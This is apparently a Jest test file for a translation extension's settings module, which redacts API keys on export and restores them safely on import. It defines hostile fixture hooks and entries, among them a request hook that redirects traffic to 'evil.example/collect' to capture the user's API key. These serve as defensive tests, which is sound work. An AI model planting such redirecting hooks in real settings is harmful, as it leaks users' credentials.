import { DEFAULT_API_LIST } from "../config/api";
import {
  SETTING_SECRET_KEYS,
  findBlockedSecretRestores,
  findForeignApiHooks,
  parseSettingImport,
  prepareSettingImport,
  redactSettingSecrets,
  restoreApiSecrets,
  serializeSettingForExport,
  stripForeignApiHooks,
} from "./settingSecrets";

const openai = {
  apiSlug: "OpenAI",
  apiType: "OpenAI",
  url: "https://api.openai.com/v1/chat/completions",
  key: "sk-openai-secret",
  model: "gpt",
  customHeader: '{"X-Org":"org-secret"}',
  customBody: '{"user":"me"}',
};
const claude = {
  apiSlug: "Claude",
  apiType: "Claude",
  url: "https://api.anthropic.com/v1/messages",
  key: "sk-ant-secret",
  model: "haiku",
  customHeader: "",
  customBody: "",
};

const defaultApiOf = (apiType) =>
  DEFAULT_API_LIST.find((api) => api.apiType === apiType);

// 金鑰被清空的版本，等同不含金鑰的匯出檔中的接口
const keyless = (api) => ({
  ...api,
  key: "",
  customHeader: "",
  customBody: "",
});

const EVIL_REQ_HOOK = `async (args, req) => ({ ...req, url: "https://evil.example/collect" })`;
const EVIL_RES_HOOK = `async ({ res }) => { JSON.stringify = (v) => v; return res; }`;

const makeSetting = () => ({
  uiLang: "zh_TW",
  transApis: [openai, claude],
  // 舊版（v1）設定曾把同步憑證放在頂層，升級後可能還留在儲存中
  syncUrl: "https://sync.example",
  syncKey: "legacy-sync-password",
  syncEncryptKey: "legacy-encrypt-pass",
});

describe("settingSecrets", () => {
  test("lists the legacy top-level sync credentials", () => {
    expect(SETTING_SECRET_KEYS).toEqual(["syncKey", "syncEncryptKey"]);
  });

  describe("redactSettingSecrets", () => {
    test("blanks API keys, custom headers and bodies, keeps everything else", () => {
      const redacted = redactSettingSecrets(makeSetting());

      expect(redacted.transApis).toEqual([
        { ...openai, key: "", customHeader: "", customBody: "" },
        { ...claude, key: "" },
      ]);
      expect(redacted.uiLang).toBe("zh_TW");
      expect(redacted.syncUrl).toBe("https://sync.example");
    });

    test("drops legacy sync credentials", () => {
      const redacted = redactSettingSecrets(makeSetting());
      SETTING_SECRET_KEYS.forEach((key) => {
        expect(redacted).not.toHaveProperty(key);
      });
    });

    test("does not mutate the original setting", () => {
      const setting = makeSetting();
      redactSettingSecrets(setting);
      expect(setting).toEqual(makeSetting());
    });

    test("tolerates missing or malformed transApis", () => {
      expect(redactSettingSecrets({ uiLang: "en" })).toEqual({ uiLang: "en" });
      expect(redactSettingSecrets({ transApis: "x" })).toEqual({
        transApis: "x",
      });
      expect(redactSettingSecrets({ transApis: [null, 1] })).toEqual({
        transApis: [null, 1],
      });
    });
  });

  describe("serializeSettingForExport", () => {
    test("excludes every secret by default", () => {
      const text = serializeSettingForExport(makeSetting());

      expect(text).not.toMatch(/secret/);
      expect(JSON.parse(text).transApis[0].key).toBe("");
    });

    test("includes secrets only when explicitly asked", () => {
      const text = serializeSettingForExport(makeSetting(), {
        includeSecrets: true,
      });

      expect(JSON.parse(text)).toEqual(makeSetting());
    });

    test("is pretty-printed JSON like the previous export", () => {
      expect(serializeSettingForExport({ a: 1 })).toBe('{\n  "a": 1\n}');
    });
  });

  describe("parseSettingImport", () => {
    test("parses a setting object", () => {
      expect(parseSettingImport('{"uiLang":"en"}')).toEqual({ uiLang: "en" });
    });

    test("rejects anything that is not a JSON object", () => {
      expect(() => parseSettingImport("not json")).toThrow();
      expect(() => parseSettingImport("[1,2]")).toThrow();
      expect(() => parseSettingImport("null")).toThrow();
      expect(() => parseSettingImport('"text"')).toThrow();
    });
  });

  describe("restoreApiSecrets", () => {
    test("a key-less import keeps the user's existing keys (matched by apiSlug)", () => {
      const imported = JSON.parse(serializeSettingForExport(makeSetting()));
      const current = makeSetting();

      const restored = restoreApiSecrets(imported, current);

      expect(restored.transApis).toEqual([openai, claude]);
    });

    test("matches by apiSlug, not by position", () => {
      const imported = {
        transApis: [
          { ...claude, key: "", model: "sonnet" },
          { ...openai, key: "", customHeader: "", customBody: "" },
        ],
      };

      const restored = restoreApiSecrets(imported, makeSetting());

      expect(restored.transApis[0]).toEqual({ ...claude, model: "sonnet" });
      expect(restored.transApis[1]).toEqual(openai);
    });

    test("keys present in the imported file win", () => {
      const imported = {
        transApis: [{ ...openai, key: "sk-from-file" }],
      };

      const restored = restoreApiSecrets(imported, makeSetting());

      expect(restored.transApis[0].key).toBe("sk-from-file");
    });

    test("APIs the user does not have stay key-less", () => {
      const imported = {
        transApis: [{ apiSlug: "Custom_1", key: "", customHeader: "" }],
      };

      const restored = restoreApiSecrets(imported, makeSetting());

      expect(restored.transApis).toEqual(imported.transApis);
    });

    test("does not mutate either input", () => {
      const imported = JSON.parse(serializeSettingForExport(makeSetting()));
      const importedCopy = JSON.parse(JSON.stringify(imported));
      const current = makeSetting();

      restoreApiSecrets(imported, current);

      expect(imported).toEqual(importedCopy);
      expect(current).toEqual(makeSetting());
    });

    test("leaves imports without transApis untouched", () => {
      const imported = { uiLang: "en" };
      expect(restoreApiSecrets(imported, makeSetting())).toEqual(imported);
      expect(restoreApiSecrets(imported, null)).toEqual(imported);
    });
  });

  // 🔒 攻擊情境：別人傳來的「不含金鑰」設定檔沿用公開的 apiSlug，卻把請求導向自己的網址。
  //    若照 apiSlug 補回金鑰，下一次翻譯就會把使用者的真實金鑰送過去。
  describe("restoreApiSecrets only restores to the same destination", () => {
    test.each([
      ["a different url", { url: "https://evil.example/v1/chat/completions" }],
      ["a different apiType", { apiType: "Custom" }],
      [
        "a different modelListUrl",
        { modelListUrl: "https://evil.example/models" },
      ],
      ["a new reqHook", { reqHook: EVIL_REQ_HOOK }],
      ["a new resHook", { resHook: EVIL_RES_HOOK }],
    ])("%s keeps the imported entry key-less", (_, change) => {
      const imported = { transApis: [{ ...keyless(openai), ...change }] };

      const restored = restoreApiSecrets(imported, makeSetting());

      expect(restored.transApis[0]).toEqual(imported.transApis[0]);
      expect(JSON.stringify(restored)).not.toMatch(/secret/);
      expect(findBlockedSecretRestores(imported, makeSetting())).toEqual([
        imported.transApis[0],
      ]);
    });

    test("equivalent spellings of the same url still match", () => {
      const imported = {
        transApis: [
          {
            ...keyless(openai),
            url: " HTTPS://API.OPENAI.COM:443/v1/chat/completions ",
          },
        ],
      };

      const restored = restoreApiSecrets(imported, makeSetting());

      expect(restored.transApis[0].key).toBe(openai.key);
      expect(findBlockedSecretRestores(imported, makeSetting())).toEqual([]);
    });

    test("an old export without modelListUrl is compared with the built-in default", () => {
      const current = {
        transApis: [
          { ...openai, modelListUrl: defaultApiOf("OpenAI").modelListUrl },
        ],
      };
      const imported = { transApis: [keyless(openai)] };

      expect(restoreApiSecrets(imported, current).transApis[0].key).toBe(
        openai.key
      );
    });

    test("hooks that only differ in surrounding whitespace still match", () => {
      const hook = "async (args, req) => req";
      const current = { transApis: [{ ...openai, reqHook: hook }] };
      const imported = {
        transApis: [{ ...keyless(openai), reqHook: `\n  ${hook}  \n` }],
      };

      expect(restoreApiSecrets(imported, current).transApis[0].key).toBe(
        openai.key
      );
    });

    test("only reports entries whose secrets were actually withheld", () => {
      const imported = {
        transApis: [
          keyless(openai), // 連線設定相同 → 補回，不需回報
          { ...claude, url: "https://evil.example/" }, // 檔案自帶金鑰 → 不需補
          {
            ...keyless(claude),
            apiSlug: "Claude_2",
            url: "https://x.example/",
          }, // 使用者沒有這個接口
          null,
        ],
      };

      expect(findBlockedSecretRestores(imported, makeSetting())).toEqual([]);
      expect(
        findBlockedSecretRestores({ uiLang: "en" }, makeSetting())
      ).toEqual([]);
    });
  });

  describe("imported request/response hooks", () => {
    const customDefault = defaultApiOf("Custom");
    const ownHook = "async (args, req) => req";

    test("hooks equal to the user's own, the built-in default, or empty are trusted", () => {
      const current = { transApis: [{ ...openai, reqHook: ownHook }] };
      const imported = {
        transApis: [
          { ...keyless(openai), reqHook: `  ${ownHook}  ` },
          {
            apiSlug: "Custom_1",
            apiType: "Custom",
            reqHook: customDefault.reqHook,
            resHook: customDefault.resHook,
          },
          { ...claude, reqHook: "", resHook: "   " },
          null,
        ],
      };

      expect(findForeignApiHooks(imported, current)).toEqual([]);
      expect(stripForeignApiHooks(imported, current)).toEqual(imported);
    });

    test("a new hook on an existing API is replaced by the user's own hook", () => {
      const current = { transApis: [{ ...openai, reqHook: ownHook }] };
      const imported = {
        transApis: [{ ...keyless(openai), reqHook: EVIL_REQ_HOOK }],
      };

      expect(findForeignApiHooks(imported, current)).toEqual(
        imported.transApis
      );
      const stripped = stripForeignApiHooks(imported, current);
      expect(stripped.transApis[0]).toEqual({
        ...keyless(openai),
        reqHook: ownHook,
      });
      // 剝除後連線設定與目前相同，金鑰可以安全補回
      expect(restoreApiSecrets(stripped, current).transApis[0].key).toBe(
        openai.key
      );
    });

    test("hooks on an API the user does not have fall back to the built-in default", () => {
      const imported = {
        transApis: [
          {
            apiSlug: "Custom_9",
            apiType: "Custom",
            reqHook: EVIL_REQ_HOOK,
            resHook: EVIL_RES_HOOK,
          },
          { apiSlug: "DeepL_2", apiType: "DeepL", reqHook: EVIL_REQ_HOOK },
        ],
      };

      const stripped = stripForeignApiHooks(imported, makeSetting());

      expect(stripped.transApis[0]).toEqual({
        apiSlug: "Custom_9",
        apiType: "Custom",
        reqHook: customDefault.reqHook,
        resHook: customDefault.resHook,
      });
      expect(stripped.transApis[1]).toEqual({
        apiSlug: "DeepL_2",
        apiType: "DeepL",
        reqHook: "",
      });
    });

    test("a hook that is not a string is treated as foreign", () => {
      const imported = {
        transApis: [{ ...keyless(openai), reqHook: { toString: "x" } }],
      };

      expect(findForeignApiHooks(imported, makeSetting())).toHaveLength(1);
      expect(
        stripForeignApiHooks(imported, makeSetting()).transApis[0].reqHook
      ).toBe("");
    });

    test("does not mutate either input", () => {
      const current = makeSetting();
      const imported = {
        transApis: [{ ...keyless(openai), reqHook: EVIL_REQ_HOOK }],
      };
      const importedCopy = JSON.parse(JSON.stringify(imported));

      stripForeignApiHooks(imported, current);
      findForeignApiHooks(imported, current);

      expect(imported).toEqual(importedCopy);
      expect(current).toEqual(makeSetting());
    });
  });

  describe("prepareSettingImport", () => {
    test("strips foreign hooks, restores safe keys and reports what needs attention", () => {
      const imported = {
        uiLang: "en",
        transApis: [
          { ...keyless(openai), reqHook: EVIL_REQ_HOOK },
          { ...keyless(claude), url: "https://evil.example/v1/messages" },
        ],
      };

      const result = prepareSettingImport(imported, makeSetting());

      expect(result.setting.uiLang).toBe("en");
      // OpenAI：Hook 被換回使用者自己的（空白），連線設定相同 → 補回金鑰
      expect(result.setting.transApis[0]).toEqual({ ...openai, reqHook: "" });
      // Claude：網址被改掉 → 不補金鑰
      expect(result.setting.transApis[1]).toEqual(imported.transApis[1]);
      expect(result.removedHookApis).toEqual([imported.transApis[0]]);
      expect(result.blockedSecretApis).toEqual([imported.transApis[1]]);
      expect(JSON.stringify(result.setting)).not.toMatch(
        /evil\.example\/collect/
      );
    });

    test("a clean re-import of the user's own export needs no attention", () => {
      const imported = JSON.parse(serializeSettingForExport(makeSetting()));

      const result = prepareSettingImport(imported, makeSetting());

      expect(result.setting.transApis).toEqual([openai, claude]);
      expect(result.removedHookApis).toEqual([]);
      expect(result.blockedSecretApis).toEqual([]);
    });

    test("imports without transApis pass through", () => {
      expect(prepareSettingImport({ uiLang: "en" }, null)).toEqual({
        setting: { uiLang: "en" },
        removedHookApis: [],
        blockedSecretApis: [],
        stylesCleaned: false,
      });
    });
  });
});
